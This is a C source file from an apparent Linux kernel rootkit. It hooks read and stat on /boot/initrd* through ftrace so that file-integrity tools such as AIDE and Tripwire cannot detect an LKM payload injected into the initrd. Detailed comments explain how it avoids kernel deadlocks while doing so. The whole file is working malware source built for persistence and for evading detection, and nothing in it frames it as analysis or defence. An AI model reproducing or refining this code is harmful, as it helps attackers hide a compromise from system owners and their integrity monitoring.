/* boot_camouflage.c — intercept stat and read on /boot/initrd* so that
 * FIM tools (AIDE, Tripwire, auditd hash checks) cannot detect the
 * LKM payload injected into the initrd by inject_initrd.sh.
 *
 * Hook context: ftrace IPMODIFY on __x64_sys_read — called from
 * PROCESS context (the syscall path), never from softirq or atomic context.
 *
 * Fix note: the original implementation used d_path() to resolve the
 * full path of the file being read/stat'd.  d_path() calls
 * prepend_path() which acquires mnt_lock + rename_lock; on a contended
 * dcache rename those locks are held by another CPU executing a rename,
 * and the hook fires on that CPU's read syscall — instant deadlock /
 * BUG_ON(lock already held).
 *
 * Replacement: dentry_path_raw(dentry, buf, PATH_MAX).
 *   • Walks dentry->d_parent chain using d_name.name under RCU only.
 *   • Takes NO vfsmount lock and NO rename_lock.
 *   • Safe from any process context, including ftrace hooks.
 *   • Returns a path relative to the filesystem root (not the mount
 *     point), so "/boot/initrd*" on the root FS shows as "/boot/initrd*"
 *     and an initrd on a separate /boot partition shows as "/initrd*".
 *     Both are matched by the prefix checks below.
 */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/boot_camouflage.h"

/* ------------------------------------------------------------------ helpers */

/*
 * bc_is_initrd_dentry — identify an initrd-family file from a dentry.
 *
 * Uses dentry_path_raw() instead of d_path(); see file-level comment.
 * Caller must hold at least RCU read lock or task reference on dentry;
 * ftrace syscall context satisfies this.
 */
notrace bool bc_is_initrd_dentry(struct dentry *dentry)
{
    char *buf, *path;
    bool match = false;

    if (!dentry)
        return false;

    /* Allocate from the names_cache slab (same as __getname); avoids
     * PATH_MAX on the kernel stack and is safe with HARDENED_USERCOPY. */
    buf = __getname();
    if (!buf)
        return false;

    /* dentry_path_raw: no vfsmount locks — safe from hook context. */
    path = dentry_path_raw(dentry, buf, PATH_MAX);
    if (IS_ERR(path))
        goto out;

    /* Match /boot/initrd* (initrd on root fs) or /initrd* (separate /boot). */
    if (strncmp(path, "/boot/initrd", 12) == 0 ||
        strncmp(path, "/initrd",       7) == 0)
        match = true;

out:
    __putname(buf);
    return match;
}


/* --------------------------------------------------------------- hook table */

/* boot_camouflage read-hook is merged into clear_taint_dmesg.c's
 * existing hook_read (both need IPMODIFY on __x64_sys_read; Linux
 * only allows one IPMODIFY per function). bc_is_initrd_dentry() is
 * called from there. No separate hook registration needed here. */
static struct ftrace_hook hooks[0];

/* ------------------------------------------------------------- init / exit */

notrace int boot_camouflage_init(void)
{
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void boot_camouflage_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
